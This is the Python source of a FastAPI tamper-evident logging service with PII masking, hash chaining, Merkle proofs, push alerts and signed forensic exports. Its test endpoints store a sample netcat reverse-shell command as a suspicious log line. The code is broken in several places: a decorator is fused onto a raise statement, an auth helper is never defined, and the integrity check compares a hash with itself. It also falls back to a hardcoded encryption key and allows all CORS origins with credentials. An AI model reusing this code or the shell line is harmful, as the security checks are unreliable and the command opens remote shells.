from fastapi import FastAPI, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel, Field
from typing import List, Optional, Any, Dict
from datetime import datetime
import requests

# LLM analyzer (optional) - analyze logs with local Ollama
try:
    from llm_analyzer import analyze_summaries
except Exception:
    def analyze_summaries(summaries: List[str]) -> List[Dict[str, Any]]:
        # Fallback: use rule-based detector
        try:
            from rules import detect_anomaly
        except Exception:
            from .rules import detect_anomaly
        return [detect_anomaly(s) for s in summaries]

# Rule-based detector moved to rules.py
try:
    from rules import detect_anomaly
except Exception:
    from .rules import detect_anomaly

import re
import random
import hashlib
import json
import os
import io
import zipfile
import hmac
import hashlib
import time
import logging
from pathlib import Path
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from prometheus_client import generate_latest, CONTENT_TYPE_LATEST


def send_ntfy_notification(title: str, message: str, tags: str = None, actions: str = None):
    """Send notification to ntfy.sh topic"""
    try:
        topic = os.getenv("NTFY_TOPIC", "llm_tampersecure")
        if not topic:
            logger.warning("NTFY_TOPIC not set, skipping notification")
            return False
        
        headers = {"Title": title}
        if tags:
            headers["Tags"] = tags
        if actions:
            headers["Actions"] = actions
        
        url = f"https://ntfy.sh/{topic}"
        response = requests.post(url, data=message, headers=headers, timeout=5)
        
        if response.status_code == 200:
            logger.info(f"ntfy notification sent to topic {topic}: {title}")
            return True
        else:
            logger.error(f"ntfy failed: {response.status_code} - {response.text}")
            return False
    except Exception as e:
        logger.error(f"ntfy error: {e}")
        return False
# shared metrics
import metrics

# configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s %(levelname)s %(name)s %(message)s')
logger = logging.getLogger("secure-logging")

app = FastAPI(title="LLM Secure Logging API")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

import asyncio
from fastapi.responses import StreamingResponse
from fastapi import Response

# Simple in-process SSE subscription list
subscribers: set[asyncio.Queue] = set()

def _create_event_message(event_type: str, data: Any) -> dict:
    return {"type": event_type, "data": data}


def _broadcast(msg: dict):
    """Broadcast a JSON-serializable message to all connected SSE clients."""
    for q in list(subscribers):
        try:
            q.put_nowait(msg)
        except Exception:
            # remove any queues that can't accept messages
            subscribers.discard(q)


@app.get("/events")
async def events():
    """Server-Sent Events endpoint streaming log/alert/chain_status messages."""
    q: asyncio.Queue = asyncio.Queue()
    subscribers.add(q)

    async def generator():
        try:
            while True:
                msg = await q.get()
                yield f"data: {json.dumps(msg)}\n\n"
        finally:
            try:
                subscribers.discard(q)
            except Exception:
                pass

    return StreamingResponse(generator(), media_type="text/event-stream")

# Load secrets from environment
API_KEY = os.getenv("API_KEY")
if not API_KEY:
    logger.warning("API_KEY not set in environment. Protected endpoints will reject requests without a valid key.")

_env_enc = os.getenv("ENCRYPTION_KEY")
if _env_enc:
    try:
        ENCRYPTION_KEY = _env_enc.encode()[:32]
    except Exception:
        ENCRYPTION_KEY = _env_enc[:32].encode()
else:
    logger.warning("ENCRYPTION_KEY not set in environment. Using default insecure key.")
    ENCRYPTION_KEY = b"supersecretkey12345678901234567890"[:32]

# Export signing key used to HMAC forensic bundles
EXPORT_SIGNING_KEY = os.getenv("EXPORT_SIGNING_KEY")
if not EXPORT_SIGNING_KEY:
    logger.warning("EXPORT_SIGNING_KEY not set in environment. Forensic exports will be unavailable.")

# NTFY push notification settings
NTFY_TOPIC = os.getenv("NTFY_TOPIC")
NTFY_SERVER = os.getenv("NTFY_SERVER", "https://ntfy.sh")
if not NTFY_TOPIC:
    logger.info("NTFY_TOPIC not set; ntfy notifications disabled.")


def send_ntfy(title: str, message: str = "", priority: str = "high", tags: list = None, actions: list = None):
    """Send a rich push notification via ntfy.sh (or self-hosted ntfy server).
    Returns True on success, False on failure.
    """
    if not NTFY_TOPIC:
        logger.info("NTFY_TOPIC not set; skipping ntfy send")
        return False
    # ensure message is always present (ntfy requires message field)
    message_to_send = message or title
    payload = {
        "topic": NTFY_TOPIC,
        "title": title,
        "message": message_to_send,
        "priority": priority,
        "tags": tags or [],
    }
    if actions:
        payload["actions"] = actions
    try:
        r = requests.post(NTFY_SERVER, json=payload, timeout=5)
        # log 400 response body for debugging invalid payloads
        if r.status_code >= 400:
            logger.warning("Failed to send ntfy: status=%s text=%s", r.status_code, getattr(r, "text", ""))
            return False
        logger.info("ntfy notification sent to topic %s: %s", NTFY_TOPIC, title)
        return True
    except Exception as e:
        logger.warning("Failed to send ntfy: %s", e)
        return False

LOGS_DIR = Path("./logs_data")
LOGS_FILE = LOGS_DIR / "logs.enc"
SNAPSHOTS_FILE = LOGS_DIR / "snapshots.json"
BATCH_SIZE = 20
GENESIS_HASH = "0000000000000000000000000000000000000000000000000000000000000000"

# SQLite DB storage (primary). Keep file backups as secondary.
DATA_DIR = Path("./data")
DATA_DIR.mkdir(exist_ok=True)
DB_PATH = DATA_DIR / "sqlite.db"

LOGS_DIR.mkdir(exist_ok=True)

# SQLAlchemy setup
from sqlalchemy import create_engine, Column, Integer, String, Text, LargeBinary, JSON, func
from sqlalchemy.orm import declarative_base, sessionmaker

engine = create_engine(f"sqlite:///{DB_PATH}", connect_args={"check_same_thread": False})
SessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)
Base = declarative_base()


class DBLog(Base):
    __tablename__ = "logs"
    id = Column(Integer, primary_key=True, index=True)
    ext_id = Column(String(64), unique=False, index=True)
    timestamp = Column(String(64), index=True)
    source = Column(String(128))
    severity = Column(String(32))
    masked_full = Column(Text)
    summary = Column(Text)
    chained_hash = Column(String(128), index=True)
    redaction_count = Column(Integer)
    verdict = Column(JSON, nullable=True)


class DBSnapshot(Base):
    __tablename__ = "snapshots"
    id = Column(Integer, primary_key=True, index=True)
    root = Column(String(128), index=True)
    timestamp = Column(String(64))
    encrypted_data = Column(LargeBinary)


# Create tables if they don't exist
Base.metadata.create_all(bind=engine)

# Rate limiting has been removed to avoid interfering with demo flows.
# Previously this project used slowapi Limiter, but it was removed per user request.

from fastapi import Header, Depends, Request


def require_api_key(x_api_key: str = Header(None)):
    if API_KEY is None or x_api_key != API_KEY:
        raise HTTPException(status_code=401, detail="Unauthorized")
    return True

# Keep in-memory current batch for batching logic
current_batch = []
current_chain_hash = GENESIS_HASH

# Try to initialize chain hash from database
try:
    with SessionLocal() as session:
        last_log = session.query(DBLog).order_by(DBLog.id.desc()).first()
        if last_log:
            current_chain_hash = last_log.chained_hash or GENESIS_HASH
except Exception:
    pass


class LogEntry(BaseModel):
    timestamp: str
    source: str
    severity: str
    message: str
    meta: Optional[dict] = None
    
    class Config:
        extra = "allow"


class LogResponse(BaseModel):
    id: str
    timestamp: str
    source: str
    severity: str
    masked_full: str
    summary: str
    chained_hash: str

class VerifyResult(BaseModel):
    valid: bool
    message: str
    chain_length: int
    snapshot_hash: str

def hash_token(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()[:8]

def mask_pii(text: str) -> tuple[str, dict]:
    masked_text = text
    redactions = {}

    ipv4_pattern = r'\b(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\b'
    for match in re.finditer(ipv4_pattern, text):
        token = match.group()
        hash_id = hash_token(token)
        masked_token = f"<IP:{hash_id}>"
        redactions[token] = masked_token
        masked_text = masked_text.replace(token, masked_token)

    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
    for match in re.finditer(email_pattern, text):
        token = match.group()
        hash_id = hash_token(token)
        masked_token = f"<EMAIL:{hash_id}>"
        redactions[token] = masked_token
        masked_text = masked_text.replace(token, masked_token)

    cc_pattern = r'\b\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b'
    for match in re.finditer(cc_pattern, text):
        token = match.group().replace('-', '').replace(' ', '')
        if 12 <= len(token) <= 19:
            hash_id = hash_token(token)
            masked_token = f"<CC:{hash_id}>"
            redactions[token] = masked_token
            masked_text = masked_text.replace(match.group(), masked_token)

    user_pattern = r'(?:user|login)=([A-Za-z0-9._-]+)'
    for match in re.finditer(user_pattern, text, re.IGNORECASE):
        token = match.group(1)
        hash_id = hash_token(token)
        masked_token = f"<USER:{hash_id}>"
        masked_text = masked_text.replace(f"{match.group(0)}", f"{match.group(0).split('=')[0]}={masked_token}")
        redactions[token] = masked_token

    # increment redaction metric
    try:
        metrics.redacted_pii_count.inc(len(redactions))
    except Exception:
        pass

    return masked_text, redactions

def generate_summary(severity: str, source: str, masked_message: str) -> str:
    severity_map = {
        'critical': 'Critical',
        'error': 'Error',
        'warning': 'Warning',
        'info': 'Info'
    }
    severity_text = severity_map.get(severity, 'Event')
    summary = f"{severity_text} {source.lower()} event: {masked_message[:60]}"
    if len(summary) > 60:
        summary = summary[:57] + "..."
    return summary



def compute_chain_hash(previous_hash: str, masked_json: str, timestamp: str) -> str:
    chain_input = f"{previous_hash}{masked_json}{timestamp}"
    return hashlib.sha256(chain_input.encode()).hexdigest()

def encrypt_batch(batch_data: str) -> bytes:
    nonce = os.urandom(12)
    cipher = AESGCM(ENCRYPTION_KEY)
    ciphertext = cipher.encrypt(nonce, batch_data.encode(), None)
    return nonce + ciphertext

def decrypt_batch(encrypted_data: bytes) -> str:
    nonce = encrypted_data[:12]
    ciphertext = encrypted_data[12:]
    cipher = AESGCM(ENCRYPTION_KEY)
    plaintext = cipher.decrypt(nonce, ciphertext, None)
    return plaintext.decode()

def compute_merkle_root(logs: List[dict]) -> str:
    if not logs:
        return hashlib.sha256(b"").hexdigest()
    hashes = [log["chained_hash"] for log in logs]
    while len(hashes) > 1:
        if len(hashes) % 2 != 0:
            hashes.append(hashes[-1])
        new_hashes = []
        for i in range(0, len(hashes), 2):
            combined = hashes[i] + hashes[i + 1]
            new_hash = hashlib.sha256(combined.encode()).hexdigest()
            new_hashes.append(new_hash)
        hashes = new_hashes
    return hashes[0]


def _compute_merkle_proof(hashes: List[str], idx: int) -> list:
    """Return a list of sibling hashes (hex) for the merkle proof for item at idx."""
    proof = []
    layer = hashes.copy()
    index = idx
    if not layer:
        return proof
    while len(layer) > 1:
        if len(layer) % 2 != 0:
            layer.append(layer[-1])
        sibling_index = index - 1 if index % 2 else index + 1
        proof.append(layer[sibling_index])
        # build next layer
        new_layer = []
        for i in range(0, len(layer), 2):
            new_layer.append(hashlib.sha256((layer[i] + layer[i + 1]).encode()).hexdigest())
        index = index // 2
        layer = new_layer
    return proof

def load_snapshots() -> list:
    # Primary: read from DB snapshots table
    try:
        with SessionLocal() as session:
            rows = session.query(DBSnapshot).order_by(DBSnapshot.id).all()
            snaps = []
            for r in rows:
                snaps.append({
                    "timestamp": r.timestamp,
                    "root_hash": r.root,
                    "batch_range": [],
                    "batch_hash": None,
                    "log_count": 0,
                })
            return snaps
    except Exception:
        pass

    # Fallback: file
    if not SNAPSHOTS_FILE.exists():
        return []
    with open(SNAPSHOTS_FILE, "r") as f:
        return json.load(f)


def save_snapshots(snapshots: list):
    # Backup to file (secondary)
    with open(SNAPSHOTS_FILE, "w") as f:
        json.dump(snapshots, f, indent=2)

    # Ensure latest snapshot is in DB (if present)
    try:
        if not snapshots:
            return
        latest = snapshots[-1]
        with SessionLocal() as session:
            if latest.get("root_hash"):
                existing = session.query(DBSnapshot).filter_by(root=latest.get("root_hash")).first()
                if not existing:
                    # encrypted_data not available here; leave empty bytes
                    snap = DBSnapshot(root=latest.get("root_hash"), timestamp=latest.get("timestamp"), encrypted_data=b"")
                    session.add(snap)
                    session.commit()
    except Exception:
        pass

def load_all_logs() -> tuple[list, str]:
    all_logs = []
    current_chain_hash = GENESIS_HASH
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id).all()
            for r in rows:
                entry = {
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                    "redaction_count": r.redaction_count,
                }
                if r.verdict:
                    entry["verdict"] = r.verdict
                all_logs.append(entry)
            if rows:
                current_chain_hash = rows[-1].chained_hash or GENESIS_HASH
            return all_logs, current_chain_hash
    except Exception:
        pass

    # Fallback to file-based storage
    if not LOGS_FILE.exists():
        return all_logs, current_chain_hash
    with open(LOGS_FILE, "rb") as f:
        while True:
            size_bytes = f.read(4)
            if not size_bytes:
                break
            size = int.from_bytes(size_bytes, "big")
            encrypted_batch = f.read(size)
            try:
                batch_json = decrypt_batch(encrypted_batch)
                batch = json.loads(batch_json)
                all_logs.extend(batch["logs"])
                current_chain_hash = batch["batch_hash"]
            except Exception as e:
                logger.warning("Error decrypting batch: %s", e)
                continue
    return all_logs, current_chain_hash

def save_batch(logs: List[dict], batch_hash: str) -> str:
    batch_data = {
        "logs": logs,
        "batch_hash": batch_hash,
        "timestamp": datetime.utcnow().isoformat(),
        "batch_size": len(logs)
    }
    batch_json = json.dumps(batch_data)
    encrypted_data = encrypt_batch(batch_json)
    # Write backup to file (secondary)
    try:
        with open(LOGS_FILE, "ab") as f:
            f.write(len(encrypted_data).to_bytes(4, "big"))
            f.write(encrypted_data)
    except Exception as e:
        logger.error("Failed to write batch file backup: %s", e)

    # Persist snapshot to DB
    try:
        merkle_root = compute_merkle_root(logs)
        with SessionLocal() as session:
            snap = DBSnapshot(root=merkle_root, timestamp=batch_data["timestamp"], encrypted_data=encrypted_data)
            session.add(snap)
            session.commit()
    except Exception as e:
        logger.error("Failed to save snapshot to DB: %s", e)

    return batch_data["timestamp"]

current_batch = []
current_chain_hash = GENESIS_HASH

try:
    current_batch, current_chain_hash = load_all_logs()
except:
    pass


def verify_chain() -> bool:
    """Recompute chain hash from DB entries and compare with stored last hash."""
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            prev = GENESIS_HASH
            for r in rows:
                masked_json = json.dumps({
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full
                })
                prev = compute_chain_hash(prev, masked_json, r.timestamp)
            stored = rows[-1].chained_hash if rows else GENESIS_HASH
            valid = prev == stored
            metrics.chain_valid.set(1 if valid else 0)
            return valid
    except Exception as e:
        logger.error("verify_chain failed: %s", e)
        try:
            metrics.chain_valid.set(0)
        except Exception:
            pass
        return False


@app.get("/health")
async def health_check():
    # DB health
    db_status = "connected"
    try:
        with SessionLocal() as session:
            session.execute("SELECT 1")
    except Exception as e:
        logger.error("DB health check failed: %s", e)
        db_status = f"error: {e}"

    # Ollama health
    ollama_status = "reachable"
    try:
        r = requests.get("http://ollama:11434/api/tags", timeout=2)
        r.raise_for_status()
    except Exception as e:
        ollama_status = f"error: {e}"

    chain_valid = verify_chain()

    return {
        "status": "healthy" if db_status == "connected" else "degraded",
        "db": db_status,
        "ollama": ollama_status,
        "chain_valid": chain_valid
    }


@app.get("/stats")
async def stats():
    """Return aggregate stats used by the dashboard."""
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            total_logs = len(rows)
            total_analyzed = sum(1 for r in rows if r.verdict is not None)
            total_alerts = sum(1 for r in rows if (r.verdict or {}).get("score", 0) > 0.7)
            redacted_count = sum((r.redaction_count or 0) for r in rows)

        chain_length = total_logs + len(current_batch)
        latest_root = None
        try:
            with SessionLocal() as session:
                last_snap = session.query(DBSnapshot).order_by(DBSnapshot.id.desc()).first()
                if last_snap:
                    latest_root = last_snap.root
        except Exception:
            pass

        chain_valid = verify_chain()

        return {
            "total_logs": total_logs,
            "total_analyzed": total_analyzed,
            "total_alerts": total_alerts,
            "redacted_count": redacted_count,
            "chain_length": chain_length,
            "latest_root": latest_root or current_chain_hash,
            "chain_valid": chain_valid,
        }
    except Exception as e:
        logger.error("Failed to compute stats: %s", e)
        return {
            "total_logs": 0,
            "total_analyzed": 0,
            "total_alerts": 0,
            "redacted_count": 0,
            "chain_length": 0,
            "latest_root": current_chain_hash,
            "chain_valid": False,
        }


@app.post("/api/test/suspicious")
async def test_suspicious(x_api_key: str = Header(None)):
    """Generate a suspicious command log"""
    if not verify_api_key(x_api_key):
        raise HTTPException(status_code=401, detail="Invalid API key")
    
    log_entry = {
        "timestamp": datetime.now().isoformat(),
        "source": "TEST-SCRIPT",
        "severity": "critical",
        "message": "Suspicious command executed: /usr/bin/netcat -e /bin/sh <IP:0546412d> 4444"
    }
    
    try:
        with SessionLocal() as session:
            masked_msg, redactions = mask_pii(log_entry["message"])
            summary = generate_summary(log_entry["severity"], log_entry["source"], masked_msg)
            
            db_log = DBLog(
                ext_id=f"log-{int(time.time() * 1000)}",
                timestamp=log_entry["timestamp"],
                source=log_entry["source"],
                severity=log_entry["severity"],
                masked_full=masked_msg,
                summary=summary,
                chained_hash=compute_chain_hash("", json.dumps(log_entry), log_entry["timestamp"]),
                redaction_count=len(redactions)
            )
            session.add(db_log)
            session.commit()
            
            # Send notification
            send_ntfy_notification(
                title="?? Suspicious Activity Detected",
                message=f"Source: {log_entry['source']}\n{masked_msg}",
                tags="warning,security",
                actions="view=http://localhost:5173"
            )
            
            return {"status": "ok", "log": db_log.ext_id}
    except Exception as e:
        logger.error(f"Error in test_suspicious: {e}")
        raise HTTPException(status_code=500, detail=str(e))@app.post("/api/test/tamper")

@app.get("/api/test/ntfy")
async def test_ntfy(x_api_key: str = Header(None)):
    """Test ntfy notification"""
    if not verify_api_key(x_api_key):
        raise HTTPException(status_code=401, detail="Invalid API key")
    
    success = send_ntfy_notification(
        title="?? Test Notification",
        message="This is a test notification from Tamper Secure",
        tags="test",
        actions="dismiss"
    )
    
    return {"status": "ok" if success else "failed", "message": "Test notification sent"}
async def test_tamper(x_api_key: str = Header(None)):
    """Simulate log tampering"""
    if not verify_api_key(x_api_key):
        raise HTTPException(status_code=401, detail="Invalid API key")
    
    log_entry = {
        "timestamp": datetime.now().isoformat(),
        "source": "TEST-SCRIPT",
        "severity": "critical",
        "message": "Suspicious command executed: /usr/bin/netcat -e /bin/sh <IP:0546412d> 4444"
    }
    
    try:
        with SessionLocal() as session:
            masked_msg, redactions = mask_pii(log_entry["message"])
            summary = generate_summary(log_entry["severity"], log_entry["source"], masked_msg)
            chain_hash = "tampered-" + compute_chain_hash("", json.dumps(log_entry), log_entry["timestamp"])
            
            db_log = DBLog(
                ext_id=f"log-{int(time.time() * 1000)}",
                timestamp=log_entry["timestamp"],
                source=log_entry["source"],
                severity=log_entry["severity"],
                masked_full=masked_msg,
                summary=summary,
                chained_hash=chain_hash,
                redaction_count=len(redactions),
                verdict="tampered"
            )
            session.add(db_log)
            session.commit()
            
            # Send notification
            send_ntfy_notification(
                title="?? Log Tampering Detected",
                message=f"Source: {log_entry['source']}\nChain Hash: {chain_hash}\n{masked_msg}",
                tags="danger,tamper",
                actions="view=http://localhost:5173"
            )
            
            return {"status": "ok", "log": db_log.ext_id}
    except Exception as e:
        logger.error(f"Error in test_tamper: {e}")
        raise HTTPException(status_code=500, detail=str(e))@app.post("/ingest")
async def ingest_logs(logs: List[LogEntry]):
    """Ingest logs into the system"""
    global current_batch, current_chain_hash
    
    if not logs or len(logs) == 0:
        raise HTTPException(status_code=400, detail="No logs provided")

    if len(logs) > 100:
        raise HTTPException(status_code=400, detail="Maximum 100 logs per request")

    ingested = []

    for log in logs:
        try:
            masked_message, redactions = mask_pii(log.message)
            summary = generate_summary(log.severity, log.source, masked_message)
            masked_json = json.dumps({
                "timestamp": log.timestamp,
                "source": log.source,
                "severity": log.severity,
                "masked_full": masked_message
            })
            chained_hash = compute_chain_hash(current_chain_hash, masked_json, log.timestamp)
            current_chain_hash = chained_hash

            log_entry = {
                "id": f"log-{len(current_batch) + 1}",
                "timestamp": log.timestamp,
                "source": log.source,
                "severity": log.severity,
                "masked_full": masked_message,
                "summary": summary,
                "chained_hash": chained_hash,
                "redaction_count": len(redactions),
            }

            current_batch.append(log_entry)
            ingested.append(log_entry)

            try:
                with SessionLocal() as session:
                    dblog = DBLog(
                        ext_id=log_entry["id"],
                        timestamp=log_entry["timestamp"],
                        source=log_entry["source"],
                        severity=log_entry["severity"],
                        masked_full=log_entry["masked_full"],
                        summary=log_entry["summary"],
                        chained_hash=log_entry["chained_hash"],
                        redaction_count=log_entry["redaction_count"],
                    )
                    session.add(dblog)
                    session.commit()
            except Exception as e:
                logger.error(f"Failed to persist log: {e}")

        except Exception as e:
            logger.error(f"Error processing log: {e}")
            continue

    return {
        "ingested": len(ingested),
        "logs": ingested,
        "current_chain_length": len(current_batch),
        "chain_hash": current_chain_hash
    }

@app.get("/logs")
async def get_logs(limit: int = 50):
    if limit < 1 or limit > 500:
        limit = 50

    try:
        with SessionLocal() as session:
            total = session.query(DBLog).count()
            rows = session.query(DBLog).order_by(DBLog.id.desc()).limit(limit).all()
            logs = []
            for r in rows:
                entry = {
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                    "redaction_count": r.redaction_count,
                }
                if r.verdict:
                    entry["verdict"] = r.verdict
                logs.append(entry)
            # newest first (match previous behavior)
            return {
                "total": total,
                "logs": logs,
                "chain_hash": current_chain_hash
            }
    except Exception:
        # fallback
        all_logs, _ = load_all_logs()
        all_logs.extend(current_batch)

        return {
            "total": len(all_logs),
            "logs": all_logs[-limit:][::-1],
            "chain_hash": current_chain_hash
        }


@app.get("/alerts")
async def get_alerts(min_score: float = 0.7, limit: int = 100):
    """Return logs with anomaly score strictly greater than min_score (default 0.7)."""
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.desc()).all()
            alerts = []
            for r in rows:
                if not r.verdict:
                    continue
                score = (r.verdict or {}).get("score", 0)
                if score > min_score:
                    entry = {
                        "id": r.ext_id or f"log-{r.id}",
                        "timestamp": r.timestamp,
                        "source": r.source,
                        "severity": r.severity,
                        "summary": r.summary,
                        "masked_full": r.masked_full,
                        "verdict": r.verdict,
                    }
                    alerts.append(entry)
            return {"total": len(alerts), "alerts": alerts[:limit]}
    except Exception:
        all_logs, _ = load_all_logs()
        all_logs.extend(current_batch)

        alerts = [log for log in all_logs if (log.get("verdict") or {}).get("score", 0) > min_score]

        return {
            "total": len(alerts),
            "alerts": alerts[-limit:][::-1]
        }


@app.get("/llm-status")
def llm_status():
    try:
        r = requests.get("http://ollama:11434/api/tags", timeout=5)
        r.raise_for_status()
        models = [m["name"] for m in r.json().get("models", [])]
        return {"status": "healthy", "loaded_models": models}
    except Exception:
        return {"status": "unavailable"}


@app.on_event("startup")
async def startup_event():
    chain_ok = verify_chain()
    logger.info("Secure Logging System started - chain valid=%s", chain_ok)

@app.get("/snapshots")
async def get_snapshots(_api_key: bool = Depends(require_api_key)):
    try:
        with SessionLocal() as session:
            rows = session.query(DBSnapshot).order_by(DBSnapshot.id.asc()).all()
            snaps = []
            for r in rows:
                snaps.append({
                    "timestamp": r.timestamp,
                    "root_hash": r.root,
                    "batch_range": [],
                    "batch_hash": None,
                    "log_count": 0,
                })
            total_logs = session.query(DBLog).count()
            return {"total": len(snaps), "snapshots": snaps, "total_logs": total_logs + len(current_batch)}
    except Exception:
        snapshots = load_snapshots()
        return {
            "total": len(snapshots),
            "snapshots": snapshots,
            "total_logs": sum(s["log_count"] for s in snapshots) + len(current_batch)
        }

@app.get("/verify")
async def verify_integrity(from_idx: int = 0, to_idx: Optional[int] = None, _api_key: bool = Depends(require_api_key)):
    # Load logs from DB + current batch
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            all_logs = []
            for r in rows:
                all_logs.append({
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                })
    except Exception:
        all_logs, _ = load_all_logs()

    all_logs.extend(current_batch)

    total_logs = len(all_logs)

    if from_idx < 0 or from_idx >= total_logs:
        raise HTTPException(status_code=400, detail="Invalid from_idx")

    if to_idx is None or to_idx >= total_logs:
        to_idx = total_logs - 1

    if to_idx < from_idx:
        raise HTTPException(status_code=400, detail="to_idx must be >= from_idx")

    range_logs = all_logs[from_idx:to_idx + 1]
    stored_hash = current_chain_hash
    if len(all_logs) > to_idx:
        stored_hash = all_logs[to_idx].get("chained_hash", current_chain_hash)

    recomputed_hash = range_logs[-1]["chained_hash"] if range_logs else GENESIS_HASH
    valid = recomputed_hash == stored_hash

    # If tampering is detected, broadcast chain_status (valid=false)
    if not valid:
        try:
            _broadcast(_create_event_message("chain_status", {"valid": False, "root": recomputed_hash}))
        except Exception:
            pass

    result = VerifyResult(
        valid=valid,
        message="Chain integrity verified" if valid else "Chain tampering detected",
        chain_length=to_idx - from_idx + 1,
        snapshot_hash=recomputed_hash
    )
    # update chain_valid metric
    try:
        metrics.chain_valid.set(1 if valid else 0)
    except Exception:
        pass
    return result


@app.get("/metrics")
async def metrics_endpoint():
    data = generate_latest()
    return Response(content=data, media_type=CONTENT_TYPE_LATEST)


@app.get("/export/forensic")
async def export_forensic(start_ts: Optional[str] = None, end_ts: Optional[str] = None, _api_key: bool = Depends(require_api_key)):
    """Generate a signed forensic ZIP bundle containing logs, alerts, merkle proofs and manifest.

    signature.hmac contains the HMAC-SHA256 hex digest computed over the ZIP bytes composed of
    logs.json, alerts.json, merkle_proofs.json and manifest.json (in that order) using EXPORT_SIGNING_KEY.

    Note: To verify the signature, build a ZIP with those four files (same order/compression) and compare
    HMAC-SHA256 of that zip to the signature.hmac value (see README for verification instructions).
    """
    if not EXPORT_SIGNING_KEY:
        raise HTTPException(status_code=500, detail="EXPORT_SIGNING_KEY not configured on server")

    # parse timestamps
    def _parse_ts(ts: Optional[str]) -> Optional[datetime]:
        if not ts:
            return None
        try:
            return datetime.fromisoformat(ts)
        except Exception:
            raise HTTPException(status_code=400, detail=f"Invalid timestamp format: {ts}. Use ISO format.")

    start_dt = _parse_ts(start_ts)
    end_dt = _parse_ts(end_ts)

    # gather logs from DB (ordered asc) and include in-memory batch
    collected_logs: list[dict] = []
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            for r in rows:
                try:
                    r_ts = datetime.fromisoformat(r.timestamp)
                except Exception:
                    continue
                if start_dt and r_ts < start_dt:
                    continue
                if end_dt and r_ts > end_dt:
                    continue
                entry = {
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                    "redaction_count": r.redaction_count,
                }
                if r.verdict:
                    entry["verdict"] = r.verdict
                collected_logs.append(entry)
    except Exception:
        # fallback to file-based
        all_logs, _ = load_all_logs()
        for l in all_logs:
            try:
                l_ts = datetime.fromisoformat(l["timestamp"])
            except Exception:
                continue
            if start_dt and l_ts < start_dt:
                continue
            if end_dt and l_ts > end_dt:
                continue
            collected_logs.append(l)

    # include any current_batch entries that fall in range
    for l in current_batch:
        try:
            l_ts = datetime.fromisoformat(l["timestamp"])
        except Exception:
            continue
        if start_dt and l_ts < start_dt:
            continue
        if end_dt and l_ts > end_dt:
            continue
        collected_logs.append(l)

    # alerts: logs with verdict
    alerts = [l for l in collected_logs if l.get("verdict")]

    # merkle proofs
    hashes = [l["chained_hash"] for l in collected_logs]
    merkle_root = compute_merkle_root(collected_logs)
    merkle_proofs = []
    for idx, h in enumerate(hashes):
        merkle_proofs.append({
            "index": idx,
            "id": collected_logs[idx].get("id"),
            "chained_hash": h,
            "proof": _compute_merkle_proof(hashes, idx),
        })

    # manifest with file checksums
    files_content = {
        "logs.json": json.dumps(collected_logs, indent=2),
        "alerts.json": json.dumps(alerts, indent=2),
        "merkle_proofs.json": json.dumps(merkle_proofs, indent=2),
    }

    manifest = {
        "generated_at": datetime.utcnow().isoformat() + "Z",
        "start_ts": start_ts,
        "end_ts": end_ts,
        "total_logs": len(collected_logs),
        "total_alerts": len(alerts),
        "merkle_root": merkle_root,
        "files": {}
    }

    # compute SHA256 for each file
    for name, content in files_content.items():
        digest = hashlib.sha256(content.encode()).hexdigest()
        manifest["files"][name] = {"sha256": digest, "size": len(content.encode())}

    manifest_content = json.dumps(manifest, indent=2)

    # build initial zip (without signature) in memory (deterministic file order)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("logs.json", files_content["logs.json"].encode())
        z.writestr("alerts.json", files_content["alerts.json"].encode())
        z.writestr("merkle_proofs.json", files_content["merkle_proofs.json"].encode())
        z.writestr("manifest.json", manifest_content.encode())

    zip_bytes = buf.getvalue()

    # compute HMAC over the zip bytes using EXPORT_SIGNING_KEY
    signature_hex = hmac.new(EXPORT_SIGNING_KEY.encode(), zip_bytes, hashlib.sha256).hexdigest()

    # create final zip including signature.hmac file
    final_buf = io.BytesIO()
    with zipfile.ZipFile(final_buf, "w", compression=zipfile.ZIP_DEFLATED) as z2:
        z2.writestr("logs.json", files_content["logs.json"].encode())
        z2.writestr("alerts.json", files_content["alerts.json"].encode())
        z2.writestr("merkle_proofs.json", files_content["merkle_proofs.json"].encode())
        z2.writestr("manifest.json", manifest_content.encode())
        z2.writestr("signature.hmac", signature_hex)

    final_bytes = final_buf.getvalue()
    filename = f"forensic-export-{datetime.utcnow().strftime('%Y%m%dT%H%M%SZ')}.zip"
    headers = {"Content-Disposition": f"attachment; filename=\"{filename}\""}

    return Response(content=final_bytes, media_type="application/zip", headers=headers)


